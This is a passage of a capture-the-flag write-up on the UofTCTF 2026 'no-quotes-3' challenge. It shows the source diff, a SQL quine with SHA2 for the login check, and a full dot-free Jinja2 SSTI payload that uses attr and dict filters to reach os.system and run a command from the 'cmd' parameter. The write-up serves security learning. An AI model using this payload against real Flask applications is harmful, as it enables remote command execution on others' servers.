# no-quotes-3

Finally, let's talk about the third task:

```
andrey@quake7:~/Downloads$ diff no-quotes-2/src/app.py no-quotes-3/src/app.py
5c5
<
---
> import hashlib
53c53
<     blacklist = ["'", '"']
---
>     blacklist = ["'", '"', "."]
71c71
<             error="No quotes allowed!",
---
>             error="No quotes or periods allowed!",
101c101
<     if not username == row[0] or not password == row[1]:
---
>     if not username == row[0] or not hashlib.sha256(password.encode()).hexdigest() == row[1]:
```

Now the code checks that SHA256(password) is equal to the expected value. Since we already have a quine, it is easy to satisfy this condition using the MySQL built-in function `SHA2(<str>, 256)`.

The other addition is more interesting: now the WAF blocks dots! As a result, we need to reshape our SSTI payload.

## How to live without dots?

Here, filters come to the rescue. In Flask templates, we can apply some filters to our values, for example:

```
dict(aboba=1) | list | first ~ 'aboba'

x | attr('y') ~ x.y

x | attr('__getitem__')('y') ~ x['y']
```

Actually, these are all the primitives that we need! Using them, our payload mutates into:

```
{{[] | attr(dict(__class__=1) | list | first) | attr(dict(__base__=1) | list | first) | attr(dict(__subclasses__=1) | list | first)() | attr(dict(__getitem__=1) | list | first)(240)() | attr(dict(_module=1) | list | first) | attr(dict(sys=1) | list | first) | attr(dict(modules=1) | list | first) | attr(dict(__getitem__=1) | list | first)(dict(os=1) | list | first) | attr(dict(system=1) | list | first)(request | attr(dict(args=1) | list | first) | attr(dict(get=1) | list | first)(dict(cmd=1) | list | first))}}
username: {{[] | attr(dict(__class__=1) | list | first) | attr(dict(__base__=1) | list | first) | attr(dict(__subclasses__=1) | list | first)() | attr(dict(__getitem__=1) | list | first)(240)() | attr(dict(_module=1) | list | first) | attr(dict(sys=1) | list | first) | attr(dict(modules=1) | list | first) | attr(dict(__getitem__=1) | list | first)(dict(os=1) | list | first) | attr(dict(system=1) | list | first)(request | attr(dict(args=1) | list | first) | attr(dict(get=1) | list | first)(dict(cmd=1) | list | first))}}
```

This one will execute the command passed via `request.args.get('cmd')`.
The final exploit may be found here: [here](CTF/UofTCTF_quals_2026/sources/no-quotes-3/exploit.py). It is also well readable (unlike the payload above), so feel free to read it and experiment yourself.

That's all for now. Thanks for reading, and I hope it was interesting! ^~^
